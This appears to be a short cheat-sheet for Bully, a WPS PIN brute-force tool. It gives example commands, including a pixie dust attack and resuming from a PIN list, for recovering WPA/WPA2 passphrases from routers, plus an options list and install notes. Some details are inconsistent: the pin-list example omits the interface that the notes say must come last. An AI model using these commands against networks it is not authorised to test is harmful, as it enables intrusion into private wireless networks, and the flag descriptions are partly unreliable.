# Introduction
+ Bully is an alternative WPS brute-force attack tool to Reaver, written in C for speed and simpler memory use.
+ Attacks the external registrar PIN of WPS-enabled routers to recover the WPA/WPA2 passphrase.
+ Detects WPS implementations, handles lockout detection, and can resume or skip known/invalid PIN segments.
+ Supports the pixie dust attack through the bundled pixiewps integration.

# Commands
1. **Attack a specific AP on a given channel:**
```bash
$ sudo bully -b AA:BB:CC:DD:EE:FF -c 6 -v 3 wlan0mon
```
+ `-v 3` shows the most detail; the pager output keeps you informed of retries and lockouts.

2. **Run the pixie dust attack:**
```bash
$ sudo bully -b AA:BB:CC:DD:EE:FF -c 6 -S wlan0mon
```
+ Certain builds call pixiewps automatically; check your version's help output.

3. **Resume attack with a known PIN or pin file:**
```bash
$ sudo bully -b AA:BB:CC:DD:EE:FF -c 6 -p 99999970 wlan0mon
$ sudo bully -b AA:BB:CC:DD:EE:FF -c 6 /path/to/pinlist.txt
```

## Options
+ *-b*        : BSSID of the target access point
+ *-c*        : channel to hop to / lock onto
+ *-v*        : verbose level (1-3, 3 = debug)
+ *-p*        : start with a known pin
+ *-S*        : use small DH key attack (small-rsa modp)
+ *-l*        : lock wait time in seconds before retrying a locked AP
+ *--force*   : run even if the interface validation seems off

# Notes
+ On Kali: `apt install bully`.
+ On Arch: `pacman -S bully`, otherwise install via AUR.
+ Bully and reaver target the same vectors — try bully if reaver stalls and vice versa.
+ Bully expects the monitor interface name directly (e.g. `wlan0mon`) as the trailing argument.
+ Some APs raise rate limits; `-l` controls how long bully waits before trying again.
